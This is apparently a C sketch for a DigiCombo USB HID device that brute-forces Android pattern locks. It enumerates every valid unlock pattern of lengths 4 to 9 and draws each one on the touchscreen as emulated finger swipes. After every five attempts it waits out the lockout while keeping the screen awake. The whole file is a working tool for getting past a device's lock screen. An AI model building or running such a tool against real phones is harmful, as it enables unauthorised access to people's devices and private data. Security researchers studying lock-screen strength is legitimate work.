#include <stdio.h>
#include <stdbool.h>
#include <DigiCombo.h>

/*
Pattern Lock brute-forcer unoptmized
@authors Yann CAM @ycam (https://yann.cam) & Georges TAUPIN (https://www.georgestaupin.com/)

The configuration of the position of the points on the screen is defined as follows:

Screen size in mm : 93mm * 150mm (portrait of old Nexus 7.1 as example)

Pattern points position in mm :
  1 {30;69}   2 {47;69}   3 {64;69}
  4 {30;86}   5 {47;86}   6 {64;86}
  7 {30;103}  8 {47;103}  9 {64;103}

(space between dots : 17mm)

Pattern points position in % depending on screen size :
  1 {32;46}   2 {50;46}   3 {69;46}
  4 {32;57}   5 {50;57}   6 {69;57}
  7 {32;69}   8 {50;69}   9 {69;69}
*/

#define PERCENT_X_PAD_1 32
#define PERCENT_Y_PAD_1 46
#define PERCENT_X_PAD_2 50
#define PERCENT_Y_PAD_2 46
#define PERCENT_X_PAD_3 69
#define PERCENT_Y_PAD_3 46
#define PERCENT_X_PAD_4 32
#define PERCENT_Y_PAD_4 57
#define PERCENT_X_PAD_5 50
#define PERCENT_Y_PAD_5 57
#define PERCENT_X_PAD_6 69
#define PERCENT_Y_PAD_6 57
#define PERCENT_X_PAD_7 32
#define PERCENT_Y_PAD_7 69
#define PERCENT_X_PAD_8 50
#define PERCENT_Y_PAD_8 69
#define PERCENT_X_PAD_9 69
#define PERCENT_Y_PAD_9 69

#define CHARSET_SIZE 9
#define MAX_CONSECUTIVE_TRY 5

int CHARSET[CHARSET_SIZE] = {1,2,3,4,5,6,7,8,9};
int restricted_unlocked_combinations[][2] = {{13,2},{31,2},{17,4},{71,4},{28,5},{82,5},{39,6},{93,6},{46,5},{64,5},{79,8},{97,8},{19,5},{91,5},{37,5},{73,5}};
int playedCounter = 0;

// Keeps the screen on by preventing it from going to sleep during the brute-force attack.
void wakeUpkeepAlive(){
  DigiCombo.delay(200);
  DigiCombo.sendKeyStroke(KEYCODE_ESC);
  DigiCombo.sendKeyStroke(KEYCODE_ENTER);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_ENTER);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_SPACE);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_SPACE);
  DigiCombo.delay(100);
  DigiCombo.tapSingle(5000, 5000);
  DigiCombo.tapSingle(5000, 5000);
  DigiCombo.delay(100);
  for (int i = 0; i < 8000; i += 100) {
    DigiCombo.moveFinger(5000, 9000 - i);
  }
  DigiCombo.release();
}

// Draw the pattern on the screen
void playCombinaison(int password[], int length){
  if(playedCounter == MAX_CONSECUTIVE_TRY){
    for(int i = 0 ; i < 5 ; i++){
      wakeUpkeepAlive();
      DigiCombo.delay(5000);
    }
    playedCounter = 0;
  }
  for (int i = 0; i < length; i++) {
    switch(password[i]){
      case 1: DigiCombo.moveFinger(PERCENT_X_PAD_1*100, PERCENT_Y_PAD_1*100);break;
      case 2: DigiCombo.moveFinger(PERCENT_X_PAD_2*100, PERCENT_Y_PAD_2*100);break;
      case 3: DigiCombo.moveFinger(PERCENT_X_PAD_3*100, PERCENT_Y_PAD_3*100);break;
      case 4: DigiCombo.moveFinger(PERCENT_X_PAD_4*100, PERCENT_Y_PAD_4*100);break;
      case 5: DigiCombo.moveFinger(PERCENT_X_PAD_5*100, PERCENT_Y_PAD_5*100);break;
      case 6: DigiCombo.moveFinger(PERCENT_X_PAD_6*100, PERCENT_Y_PAD_6*100);break;
      case 7: DigiCombo.moveFinger(PERCENT_X_PAD_7*100, PERCENT_Y_PAD_7*100);break;
      case 8: DigiCombo.moveFinger(PERCENT_X_PAD_8*100, PERCENT_Y_PAD_8*100);break;
      case 9: DigiCombo.moveFinger(PERCENT_X_PAD_9*100, PERCENT_Y_PAD_9*100);break;
    }
  }
  DigiCombo.release();
  DigiCombo.delay(1000);
  playedCounter++;
  return;
}

bool isValidCombination(int combination[], int length, int matrix[][2], int matrixSize) {
  bool result = true;
  for (int i = 0; i < matrixSize; i++) {
    if (!result) return false;
    int key = matrix[i][0];
    int value = matrix[i][1];
    int key_position = -1;
    int value_position = -1;

    for (int j = 0; j < (length-1); j++) {
      if ((combination[j]*10+combination[j+1]) == key) key_position = j;
      if (combination[j] == value) value_position = j;
      if (combination[j+1] == value) value_position = j+1;
    }

    if (key_position != -1) {
      if (value_position != -1) {
        if (value_position > key_position) {
          result = false;
        }
      } else {
        result = false;
      }
    }
  }
  return result;
}

void generatePasswords(int password[], int index, int length, bool used[], int restricted_unlocked_combinations[][2], int matrixSize) {
  // If the password length limit is reached, play the password.
  if (index == length) {
    if (isValidCombination(password, length, restricted_unlocked_combinations, matrixSize)){
      playCombinaison(password, length);
    }
    return;
  }

  // Browse the character set and add each character to the password.
  for (int i = 0; i < CHARSET_SIZE; i++) {
    // Check if the character is already used in the password
    if (!used[i]) {
      // Add the character to the password
      password[index] = CHARSET[i];
      used[i] = true; // Mark the character as used

      // Call the function recursively for the next character
      generatePasswords(password, index + 1, length, used, restricted_unlocked_combinations, matrixSize);

      // Reset the character for the next attempt
      used[i] = false;
    }
  }
}

void setup(){
  DigiCombo.begin();
  DigiCombo.sendKeyStroke(0);
  wakeUpkeepAlive();

  DigiCombo.delay(2000);

  // Initialize the password arrays for each size and the table of points used
  int password4[4] = {0};
  int password5[5] = {0};
  int password6[6] = {0};
  int password7[7] = {0};
  int password8[8] = {0};
  int password9[9] = {0};
  bool used[CHARSET_SIZE] = {false};

  // Generate for each length all 389112 valid combinations
  generatePasswords(password4, 0, 4, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 1624 valid combinations
  generatePasswords(password5, 0, 5, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 7152 valid combinations
  generatePasswords(password6, 0, 6, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 26016 valid combinations
  generatePasswords(password7, 0, 7, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 72912 valid combinations
  generatePasswords(password8, 0, 8, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 140704 valid combinations
  generatePasswords(password9, 0, 9, used, restricted_unlocked_combinations, sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0])); // 140704 valid combinations
}

void loop(){}
